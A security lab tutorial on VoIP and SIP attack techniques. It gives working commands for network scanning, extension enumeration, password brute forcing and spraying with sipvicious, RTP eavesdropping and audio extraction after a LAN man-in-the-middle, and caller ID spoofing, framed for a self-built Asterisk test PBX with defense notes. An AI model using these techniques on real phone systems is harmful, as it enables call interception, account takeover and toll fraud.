# VoIP & Telephony Hacking — Lab

## Overview

VoIP (Voice over IP) uses SIP (Session Initiation Protocol) for signaling and RTP (Real-time Transport Protocol) for audio. Many organizations expose SIP to the internet with weak or no authentication. This lab covers SIP reconnaissance, extension enumeration, credential cracking, call interception, and PBX setup — all against your own infrastructure.

**WARNING: Test only against your own PBX/VoIP systems. Unauthorized access to phone systems is illegal.**

---

## 1. SIP Protocol Basics

SIP is text-based (like HTTP) over UDP port 5060 or TCP 5060.

| Method | Purpose |
|---|---|
| REGISTER | Register a SIP phone to a PBX |
| INVITE | Initiate a new call session |
| ACK | Confirm call setup (3-way handshake) |
| BYE | End a call |
| CANCEL | Cancel a pending INVITE |
| OPTIONS | Query capabilities (no call attempt) |
| MESSAGE | Send instant message |

A raw SIP INVITE message:

```
INVITE sip:1000@192.168.1.10 SIP/2.0
Via: SIP/2.0/UDP 192.168.1.20:5060
From: <sip:101@192.168.1.20>
To: <sip:1000@192.168.1.10>
Call-ID: abc1234@192.168.1.20
CSeq: 1 INVITE
Contact: <sip:101@192.168.1.20>
Content-Type: application/sdp
Content-Length: 128
```

---

## 2. Install Tools

```bash
sudo apt install -y sipvicious wireshark nmap
sudo apt install -y asterisk  # Optional — PBX for testing
```

### Build sipvicious from source (more up-to-date)

```bash
git clone https://github.com/EnableSecurity/sipvicious.git
cd sipvicious
python3 setup.py install --user
# Commands: svmap, svwar, svcrack, svreport, svlearn
```

Or install via pip:

```bash
pip install sipvicious
```

### Additional tools

```bash
sudo apt install -y sngrep tshark sox  # SIP packet viewer, audio tools
```

### Verify installation

```bash
svmap.py --version
sngrep --version
```

---

## 3. SIP Reconnaissance

### Scan network for SIP services

```bash
# Scan a network range for SIP devices (default port 5060 UDP)
svmap.py 192.168.1.0/24

# Scan specific IP range
svmap.py 192.168.1.100-254

# Scan with custom ports
svmap.py -p 5060,5061,5160,5161 192.168.1.0/24

# Output format options
svmap.py --output-file sip-hosts.txt 192.168.1.0/24
```

### Nmap SIP scanning

```bash
# SIP-specific NSE scripts
nmap -sU -p 5060 --script sip-methods,sip-enum-users 192.168.1.0/24

# OS detection + SIP scripts
nmap -sU -sV -p 5060 --script sip-* 192.168.1.10

# Check if SIP is exposed
nmap -sU -p 5060 YOUR_PUBLIC_IP
```

### Fingerprint PBX type with svwar

```bash
# Enumerate extensions and identify PBX software
svwar.py -e 1000-1010 192.168.1.10

# With specific user agent
svwar.py -m OPTIONS -e 1000-1050 192.168.1.10
```

### Manual PBX fingerprinting with raw SIP

```bash
#!/usr/bin/env python3
# Send OPTIONS request to fingerprint PBX
import socket

target = "192.168.1.10"
port = 5060

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

msg = (
    f"OPTIONS sip:{target} SIP/2.0\r\n"
    f"Via: SIP/2.0/UDP 192.168.1.5:5060;branch=z9hG4bKtest\r\n"
    f"From: <sip:test@{target}>\r\n"
    f"To: <sip:test@{target}>\r\n"
    f"Call-ID: test-{target}\r\n"
    f"CSeq: 1 OPTIONS\r\n"
    f"Max-Forwards: 70\r\n"
    f"Content-Length: 0\r\n\r\n"
)

sock.sendto(msg.encode(), (target, port))
sock.settimeout(2)
try:
    resp, addr = sock.recvfrom(4096)
    print(resp.decode())
    # Server header reveals PBX: "Asterisk", "FreeSWITCH", "Cisco-CUCM", etc.
except socket.timeout:
    print("No response — not a SIP service or filtered")
sock.close()
```

Save as `sip_options.py`, run: `python3 sip_options.py`

---

## 4. Extension Enumeration

### Enumerate extensions with sipvicious

```bash
# Brute force extension range
svwar.py -e 100-999 192.168.1.10

# With dictionary file
echo -e "1000\n1001\n1002\n1010\n2000\n3000\n4000" > extensions.txt
svwar.py -d extensions.txt 192.168.1.10
```

### Manual extension enumeration with curl (if web portal exists)

```bash
# Some PBXs have web interfaces
curl -s "http://192.168.1.10/admin/" | grep -i "asterisk\|freepbx\|pbx"
```

### Verify: detect valid extensions

```bash
# svwar returns extensions that exist (responded to OPTIONS)
# Example output:
# | Extension | Authentication |
# | 1000      | reqauth        |
# | 1001      | reqauth        |
# Means extensions 1000 and 1001 exist and require auth
```

---

## 5. SIP Credential Cracking

### Brute force registration passwords

```bash
# Crack password for extension 1000
svcrack.py -u 1000 -w /usr/share/wordlists/rockyou.txt 192.168.1.10

# Use specific protocol
svcrack.py -u 1000 -d rockyou.txt -m REGISTER 192.168.1.10
```

### Password spraying across extensions

```bash
#!/bin/bash
# Spray common passwords across SIP extensions
TARGET="192.168.1.10"
PASSWORDS=("1234" "0000" "password" "password123" "admin" "changeme")

for ext in 1000 1001 1002 2000 3000; do
    for pass in "${PASSWORDS[@]}"; do
        result=$(timeout 3 svcrack.py -u "$ext" -p "$pass" "$TARGET" 2>/dev/null)
        if echo "$result" | grep -qi "found"; then
            echo "[+] CRACKED: $ext / $pass"
        fi
    done
done
```

### Verify cracked credentials

```bash
# Register a SIP client (Zoiper, Linphone, MicroSIP) with the cracked extension/password
# If registration succeeds, credentials are confirmed valid
```

---

## 6. Call Interception & Eavesdropping

### ARP spoof + VoIP capture

Once you're MITM on the LAN (see Lab 11-ARP), capture VoIP traffic:

```bash
# Capture RTP audio streams (usually ports 10000-20000)
sudo tcpdump -i eth0 portrange 10000-20000 -w voip-rtp.pcap

# Capture SIP signaling + RTP
sudo tcpdump -i eth0 port 5060 or portrange 10000-20000 -w voip-full.pcap
```

### Extract audio from capture in Wireshark (GUI)

```
Open voip-full.pcap → Telephony → VoIP Calls → Select a call →
  Player → Decode → Play Streams
```

### Extract audio with tshark + sox (CLI)

```bash
# Extract RTP payload from a specific stream
tshark -r voip-full.pcap -Y "rtp.ssrc == 0x12345678" -T fields -e rtp.payload > payload.hex

# Convert hex to raw audio, then play/convert
cat payload.hex | tr -d ':' | xxd -r -p > audio.raw

# Convert to WAV (assuming G.711 mu-law at 8kHz — common for VoIP)
sox -t raw -r 8000 -e mu-law -b 8 audio.raw audio.wav

# Listen
aplay audio.wav  # or vlc audio.wav
```

**Note:** Codec detection is critical. Common codecs:
- G.711 mu-law (USA/Japan): `-e mu-law`
- G.711 a-law (Europe): `-e a-law`
- G.722: HD voice, `-r 16000 -e g722`
- G.729: Compressed, requires licensed decoder

### Verify capture worked

```bash
# Start a test call between two SIP extensions on your test PBX
# Run the tcpdump capture
# Check the pcap file size — should be non-zero
ls -la voip-full.pcap
```

---

## 7. Set Up a Test Asterisk PBX

### Install Asterisk

```bash
sudo apt install -y asterisk asterisk-config asterisk-core-sounds-en
```

### Configure SIP extensions (PJSIP)

```bash
# Backup defaults
sudo cp /etc/asterisk/pjsip.conf /etc/asterisk/pjsip.conf.bak

# Add test extensions
sudo tee -a /etc/asterisk/pjsip.conf <<'EOF'

; Extension 1000 — test user
[1000]
type=endpoint
context=default
disallow=all
allow=ulaw,alaw
auth=1000-auth
aors=1000

[1000-auth]
type=auth
auth_type=userpass
password=password123
username=1000

[1000]
type=aor
max_contacts=1

; Extension 1001
[1001]
type=endpoint
context=default
disallow=all
allow=ulaw,alaw
auth=1001-auth
aors=1001

[1001-auth]
type=auth
auth_type=userpass
password=admin123
username=1001

[1001]
type=aor
max_contacts=1
EOF
```

### Configure dialplan

```bash
sudo tee -a /etc/asterisk/extensions.conf <<'EOF'

[default]
exten => _1XXX,1,NoOp(Calling ${EXTEN})
 same => n,Dial(PJSIP/${EXTEN},30)
 same => n,Hangup()
EOF
```

### Start and verify

```bash
sudo systemctl restart asterisk
sudo systemctl status asterisk

# Connect to CLI
sudo asterisk -rvvv
# At CLI prompt:
# pjsip show endpoints
# pjsip show aors
# Type 'exit' to leave

# Extension 1000 with password "password123" should show as available
```

### Make a test call

```bash
# Install a SIP client (Linphone, Zoiper, etc.)
# Configure: username=1000, password=password123, server=your-asterisk-IP
# Configure another client as 1001
# Dial 1001 from extension 1000 — should ring
```

---

## 8. Caller ID Spoofing with Your Test PBX

```bash
# In asterisk CLI, set caller ID and originate a call
sudo asterisk -rx 'channel originate PJSIP/1001 application Playback demo-congrats'

# With custom Caller ID:
sudo asterisk -rx 'channel originate Local/1001@default extension 1001@default'

# For real caller ID spoofing to external numbers, you need a SIP trunk provider
# that allows arbitrary caller ID (many do not enforce STIR/SHAKEN)
```

---

## 9. Full VoIP Lab Script

```bash
#!/bin/bash
# VoIP security lab — scan and test your own PBX

echo "=== VoIP Security Lab ==="

# 1. Discover SIP on local network
echo "[*] Scanning local network for SIP services..."
svmap.py 192.168.1.0/24 2>/dev/null || echo "  Install: pip install sipvicious"

# 2. Check your own public IP for exposed SIP
echo "[*] Checking for exposed SIP on your own IP..."
PUBLIC_IP=$(curl -s ifconfig.me)
if [ -n "$PUBLIC_IP" ]; then
    nmap -sU -p 5060 --script sip-methods "$PUBLIC_IP" 2>/dev/null | \
        grep -E "(filtered|open|closed)"
fi

# 3. Common SIP port reference
echo ""
echo "=== Common VoIP ports ==="
echo "  5060  — SIP (UDP/TCP)"
echo "  5061  — SIP TLS (encrypted)"
echo "  5160  — SIP (Asterisk PJSIP default)"
echo "  10000-20000 — RTP audio streams"
echo "  4569  — IAX2 (Asterisk inter-Asterisk)"
echo "  2727  — MGCP (Media Gateway Control)"

# 4. Security checklist
echo ""
echo "=== VoIP Security Checklist ==="
echo "  [?] SIP exposed to internet? (nmap -sU -p 5060 \$IP)"
echo "  [?] Extensions using default passwords? (svcrack)"
echo "  [?] Extensions enumerable? (svwar)"
echo "  [?] RTP unencrypted? (tcpdump + Wireshark)"
echo "  [?] Caller ID spoofable? (no STIR/SHAKEN)"
echo "  [?] Toll fraud protection? (rate limiting per extension)"
echo "  [?] SRTP enabled? (encrypted audio)"

echo ""
echo "[+] Lab setup complete."
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| **sipvicious** (svmap, svwar, svcrack) | SIP scanning, extension enum, password cracking |
| **Wireshark / tshark** | SIP/RTP packet analysis, audio extraction |
| **sngrep** | SIP call flow viewer (terminal-based) |
| **nmap** (+ sip-* NSE scripts) | Network/SIP service discovery |
| **Asterisk** | Open-source PBX (for testing) |
| **sox** | Audio format conversion (raw → wav) |

---

## Defense Notes

- **Never expose SIP (UDP 5060) to the internet** — use a VPN, SIP TLS (5061), or IP whitelist
- **Disable OPTIONS responses** on public interfaces — prevents extension enumeration
- **Fail2ban for Asterisk** — blocks brute force registration attempts
- **Use strong extension passwords** (16+ random characters, not the extension number)
- **Enable SRTP** for encrypted audio — prevents eavesdropping
- **STIR/SHAKEN** (US) verifies caller ID authenticity at the carrier level
- **Toll fraud prevention**: rate-limit outbound calls, block premium-rate numbers
- **Geo-IP filtering**: only allow SIP registrations from expected countries
- **After this lab**: scan your own PBX with svmap + svwar to see what leaks externally
